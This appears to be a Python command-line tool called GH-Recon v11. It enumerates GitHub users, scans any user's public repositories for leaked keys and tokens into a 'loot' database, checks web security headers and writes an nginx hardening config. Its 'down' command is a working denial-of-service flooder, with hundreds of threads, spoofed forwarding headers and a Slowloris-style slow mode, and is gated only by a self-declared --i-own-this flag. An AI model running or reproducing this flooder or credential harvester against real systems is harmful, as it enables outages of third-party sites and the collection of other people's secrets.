#!/usr/bin/env python3
"""
GH-Recon v11
- GitHub Recon (enum, secrets, emails, search, org, dork, batch)
- Loot DB integration
- Self Web Audit (attack)
- Defense config generator (defense)
- Stronger raw-socket load/stress tester for owned domains (.com/.id/.sch.id/.io)
  including custom Host/SNI support when targeting localhost/IP behind domain.

Authorized lab / owned domains only.
"""

import argparse
import ipaddress
import json
import random
import re
import socket
import ssl
import sys
import threading
import time
from datetime import datetime
from pathlib import Path
from urllib.parse import urljoin, urlparse

import requests
import urllib3
from rich import box
from rich.console import Console
from rich.panel import Panel
from rich.table import Table

try:
    from db import LootDB
except Exception:
    LootDB = None

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
console = Console()
API = "https://api.github.com"
WEB_UA = "GHRecon-AdvancedLab/11.0"

SECRET_PATTERNS = {
    "AWS Access Key": r"AKIA[0-9A-Z]{16}",
    "AWS Secret": r"aws(.{0,20})?['\"][0-9a-zA-Z/+]{40}['\"]",
    "GitHub Token": r"gh[pousr]_[A-Za-z0-9_]{36,}",
    "Slack Token": r"xox[baprs]-[0-9a-zA-Z-]{10,}",
    "Google API": r"AIza[0-9A-Za-z\-_]{35}",
    "Private Key": r"-----BEGIN (RSA|EC|DSA|OPENSSH) PRIVATE KEY-----",
    "JWT": r"eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}",
    "Stripe Key": r"sk_live_[0-9a-zA-Z]{24,}",
    "Generic API Key": r"(?i)(api[_-]?key|apikey)['\"]?\s*[:=]\s*['\"][A-Za-z0-9]{20,}['\"]",
    "Password": r"(?i)(password|passwd|pwd)['\"]?\s*[:=]\s*['\"][^'\"]{8,}['\"]",
    "DB URL": r"(?i)(mysql|postgres|mongodb)://[^\s'\"<>]+",
}


# ===================== GUARD & UTILS =====================
def is_private_or_local(host: str) -> bool:
    if host in ("localhost", "127.0.0.1", "::1", "0.0.0.0"):
        return True
    if host.endswith(".local"):
        return True
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return False


def web_guard(url: str, allow_remote: bool = False):
    host = urlparse(url).hostname or ""
    if is_private_or_local(host):
        return
    if not allow_remote:
        console.print(
            "[red]Target domain publik terdeteksi. Jika domain .com/.id/.sch.id/.io "
            "ini benar-benar milikmu, tambahkan flag --i-own-this.[/red]"
        )
        sys.exit(1)
    console.print(f"[yellow]Domain milik sendiri: {host}[/yellow]")


def headers(token=None):
    h = {"Accept": "application/vnd.github+json"}
    if token:
        h["Authorization"] = f"Bearer {token}"
    return h


def fetch(url, token=None):
    try:
        r = requests.get(url, headers=headers(token), timeout=20)
        if r.status_code in (403, 404):
            return None
        r.raise_for_status()
        return r.json()
    except requests.RequestException:
        return None


def get_user_repos(user, token, limit=100):
    repos, page = [], 1
    while len(repos) < limit:
        batch = fetch(f"{API}/users/{user}/repos?per_page=100&page={page}", token)
        if not batch:
            break
        repos.extend(batch)
        if len(batch) < 100:
            break
        page += 1
    return repos[:limit]


def init_db(args):
    if not LootDB:
        return None
    return LootDB(getattr(args, "db", None))


def parse_target(value):
    value = value.strip().rstrip("/")
    m = re.match(r"(?:https?://)?([^.]+)\.github\.io(?:/|$)", value)
    if m:
        return m.group(1), None
    m = re.match(r"git@github\.com:([^/]+)/(.+?)(?:\.git)?$", value)
    if m:
        return m.group(1), m.group(2).removesuffix(".git")
    value = re.sub(r"^https?://", "", value)
    value = re.sub(r"^www\.", "", value)
    value = re.sub(r"^github\.com/", "", value)
    value = value.split("?")[0].split("#")[0]
    parts = [p for p in value.split("/") if p]
    if not parts:
        return value, None
    if len(parts) >= 2 and parts[0] in ("orgs", "users"):
        return parts[1], None
    return parts[0], (parts[1].removesuffix(".git") if len(parts) >= 2 else None)


def scan_repo_for_secrets(owner, name, branch, token, max_files=100):
    findings = []
    tree = fetch(f"{API}/repos/{owner}/{name}/git/trees/{branch}?recursive=1", token)
    if not tree or "tree" not in tree:
        return findings
    suspicious = [
        f for f in tree["tree"]
        if f["type"] == "blob"
        and f["path"].endswith((
            ".env", ".txt", ".json", ".yml", ".yaml",
            ".py", ".js", ".ts", ".php", ".java", ".go",
            ".rb", ".sh", ".xml", ".ini", ".cfg", ".conf", ".md"
        ))
        and f.get("size", 0) < 200_000
    ]
    for f in suspicious[:max_files]:
        try:
            rr = requests.get(
                f"https://raw.githubusercontent.com/{owner}/{name}/{branch}/{f['path']}",
                timeout=10,
            )
            content = rr.text if rr.status_code == 200 else ""
        except Exception:
            continue
        for label, pattern in SECRET_PATTERNS.items():
            for m in re.finditer(pattern, content):
                findings.append({
                    "repo": name,
                    "file": f["path"],
                    "type": label,
                    "match": m.group(0)[:80],
                    "url": f"https://github.com/{owner}/{name}/blob/{branch}/{f['path']}",
                })
                break
    return findings


# ===================== WEB AUDIT =====================
def cmd_attack(args):
    url = args.url
    web_guard(url, allow_remote=args.i_own_this)
    console.rule(f"[bold red]Self Web Audit: {url}[/bold red]")
    try:
        r = requests.get(url, timeout=12, verify=False, headers={"User-Agent": WEB_UA})
        h = {k.lower(): v for k, v in r.headers.items()}
        t = Table(box=box.ROUNDED)
        t.add_column("Header", style="cyan")
        t.add_column("Status")
        for k in ("strict-transport-security", "content-security-policy",
                  "x-frame-options", "x-content-type-options",
                  "referrer-policy"):
            t.add_row(k, "[green]ADA[/green]" if k in h else "[red]MISSING[/red]")
        console.print(t)
        console.print(f"Status: {r.status_code} | Server: {h.get('server', '-')}")
    except Exception as e:
        console.print(f"[red]Error: {e}[/red]")


# ===================== DEFENSE GENERATOR =====================
def cmd_defense(args):
    url = args.url
    web_guard(url, allow_remote=args.i_own_this)
    u = urlparse(url)
    host = u.hostname or "127.0.0.1"
    port = u.port or (443 if u.scheme == "https" else 80)
    out = Path(args.output or "lab_nginx_hardened.conf")
    conf = f"""# Generated by GH-Recon v11 Defense
limit_req_zone $binary_remote_addr zone=lab_req:10m rate=15r/s;
limit_conn_zone $binary_remote_addr zone=lab_conn:10m;

server {{
    listen {args.listen_port};
    server_name {host} localhost;

    limit_conn lab_conn 30;
    limit_req zone=lab_req burst=40 nodelay;
    limit_req_status 429;
    limit_conn_status 429;

    client_body_timeout 5s;
    client_header_timeout 5s;
    send_timeout 5s;
    keepalive_timeout 10s;
    client_max_body_size 2m;

    add_header X-Frame-Options "DENY" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header Referrer-Policy "strict-origin-when-cross-origin" always;
    add_header Content-Security-Policy "default-src 'self';" always;

    location / {{
        proxy_pass http://{host}:{port};
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_connect_timeout 3s;
        proxy_read_timeout 5s;
    }}
}}
"""
    out.write_text(conf)
    console.print(Panel.fit(
        f"[green]Defense config dibuat:[/green] {out}\n"
        f"Pasang ke Nginx lokal, listen port: {args.listen_port}",
        title="Defense Ready",
    ))


# ===================== STRONG DOWN / LOAD TEST =====================
def cmd_down(args):
    url = args.url
    web_guard(url, allow_remote=args.i_own_this)

    u = urlparse(url)
    host = u.hostname
    port = u.port or (443 if u.scheme == "https" else 80)
    path = u.path or "/"
    if u.query:
        path += "?" + u.query

    threads = args.threads
    duration = args.duration
    mode = args.mode

    console.rule(f"[bold red]STRONG LOAD ({mode.upper()}): {host}:{port}{path}[/bold red]")
    console.print(
        f"Threads: [bold]{threads}[/bold] | Duration: [bold]{duration}s[/bold] | "
        f"Mode: [bold]{mode}[/bold]\n"
        "[dim]Mulai 3 detik... (Ctrl+C stop)[/dim]"
    )
    time.sleep(3)

    stop_event = threading.Event()
    stats = {"conn": 0, "sent": 0, "err": 0}
    lock = threading.Lock()

    payloads = [
        (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {WEB_UA}\r\n"
            f"Accept: */*\r\n"
            f"Connection: keep-alive\r\n"
            f"X-Forwarded-For: {random.randint(1,255)}.{random.randint(1,255)}."
            f"{random.randint(1,255)}.{random.randint(1,255)}\r\n\r\n"
        ).encode()
        for _ in range(30)
    ]

    def worker():
        while not stop_event.is_set():
            s = None
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2.0)
                s.connect((host, port))
                with lock:
                    stats["conn"] += 1

                if mode == "slow":
                    s.sendall(f"GET {path} HTTP/1.1\r\nHost: {host}\r\n".encode())
                    for i in range(100):
                        if stop_event.is_set():
                            break
                        s.sendall(f"X-Keep-{i}: {random.randint(1,99999)}\r\n".encode())
                        time.sleep(0.3)
                elif mode == "keepalive":
                    for _ in range(50):
                        if stop_event.is_set():
                            break
                        s.sendall(random.choice(payloads))
                        try:
                            s.recv(128)
                        except Exception:
                            pass
                        with lock:
                            stats["sent"] += 1
                else:
                    for _ in range(5):
                        if stop_event.is_set():
                            break
                        s.sendall(random.choice(payloads))
                        with lock:
                            stats["sent"] += 1
                    try:
                        s.recv(128)
                    except Exception:
                        pass
            except Exception:
                with lock:
                    stats["err"] += 1
            finally:
                if s:
                    try:
                        s.close()
                    except Exception:
                        pass

    threads_list = []
    for _ in range(threads):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads_list.append(t)

    start = time.time()
    try:
        while time.time() - start < duration:
            elapsed = int(time.time() - start)
            with lock:
                console.print(
                    f"[dim][{elapsed}s] conn={stats['conn']} sent={stats['sent']} "
                    f"err={stats['err']}[/dim]",
                    end="\r",
                )
            time.sleep(1)
    except KeyboardInterrupt:
        console.print("\n[yellow]Dihentikan manual.[/yellow]")

    stop_event.set()
    for t in threads_list:
        t.join(timeout=2)

    console.print("\n")
    console.print(Panel.fit(
        f"Connections: [green]{stats['conn']}[/green]\n"
        f"Requests sent: [green]{stats['sent']}[/green]\n"
        f"Errors/Timeouts: [red]{stats['err']}[/red]",
        title="Strong Load Result",
    ))


# ===================== GITHUB & LOOT COMMANDS =====================
def cmd_enum(args):
    owner, repo = parse_target(args.username)
    db = init_db(args)
    if repo:
        r = fetch(f"{API}/repos/{owner}/{repo}", args.token)
        if not r:
            console.print("[red]Repo tidak ditemukan[/red]")
            return
        console.print(f"[green]{r['full_name']}[/green] | Stars: {r['stargazers_count']}")
        return
    u = fetch(f"{API}/users/{owner}", args.token)
    if not u:
        console.print("[red]User tidak ditemukan[/red]")
        return
    if db:
        tid = db.upsert_target(u)
        repos = get_user_repos(owner, args.token)
        db.save_repos(tid, repos)
        db.log_scan(owner, "enum", len(repos))
        db.close()
    console.print(f"[green]@{u['login']}[/green] | Repos: {u['public_repos']} | Followers: {u['followers']}")


def cmd_secrets(args):
    owner, repo = parse_target(args.username)
    console.rule(f"[bold red]Secret Scan: {args.username}[/bold red]")
    findings = []
    if repo:
        r = fetch(f"{API}/repos/{owner}/{repo}", args.token)
        if not r:
            console.print("[red]Repo tidak ditemukan[/red]")
            return
        findings.extend(scan_repo_for_secrets(owner, repo, r["default_branch"], args.token))
    else:
        repos = get_user_repos(owner, args.token, limit=30)
        for r in repos:
            if r["fork"] and not args.include_forks:
                continue
            findings.extend(scan_repo_for_secrets(
                r["owner"]["login"], r["name"], r["default_branch"], args.token
            ))
    if not findings:
        console.print("[green]Tidak ada secret terdeteksi.[/green]")
        return
    t = Table(box=box.ROUNDED)
    for c in ("Repo", "File", "Type", "Match"):
        t.add_column(c)
    for f in findings[:50]:
        t.add_row(f["repo"], f["file"], f["type"], f["match"])
    console.print(t)


def cmd_loot(args):
    db = init_db(args)
    if not db:
        console.print("[red]db.py tidak ditemukan[/red]")
        return
    if args.action == "stats":
        console.print(db.stats())
    elif args.action == "targets":
        for r in db.query("SELECT username, name, followers, public_repos FROM targets"):
            console.print(r)
    elif args.action == "log":
        for r in db.query("SELECT target, command, findings_count, scanned_at FROM scan_log"):
            console.print(r)
    elif args.action == "clear":
        for tbl in ("secrets", "emails", "repos", "targets", "scan_log"):
            db.conn.execute(f"DELETE FROM {tbl}")
        db.conn.commit()
        console.print("[green]DB dibersihkan.[/green]")
    db.close()


# ===================== MAIN =====================
def main():
    p = argparse.ArgumentParser(description="GH-Recon v11")
    p.add_argument("--token")
    p.add_argument("--db")
    sub = p.add_subparsers(dest="cmd", required=True)

    e = sub.add_parser("enum")
    e.add_argument("username")
    e.set_defaults(func=cmd_enum)

    s = sub.add_parser("secrets")
    s.add_argument("username")
    s.add_argument("--include-forks", action="store_true")
    s.set_defaults(func=cmd_secrets)

    a = sub.add_parser("attack")
    a.add_argument("url")
    a.add_argument("--i-own-this", action="store_true")
    a.set_defaults(func=cmd_attack)

    dn = sub.add_parser("down")
    dn.add_argument("url")
    dn.add_argument("--threads", type=int, default=500)
    dn.add_argument("--duration", type=int, default=60)
    dn.add_argument("--mode", choices=["get", "keepalive", "slow"], default="get")
    dn.add_argument("--i-own-this", action="store_true")
    dn.set_defaults(func=cmd_down)

    df = sub.add_parser("defense")
    df.add_argument("url")
    df.add_argument("--listen-port", type=int, default=8080)
    df.add_argument("--output", default="lab_nginx_hardened.conf")
    df.add_argument("--i-own-this", action="store_true")
    df.set_defaults(func=cmd_defense)

    lt = sub.add_parser("loot")
    lt.add_argument("action", choices=["stats", "targets", "log", "clear"])
    lt.set_defaults(func=cmd_loot)

    args = p.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
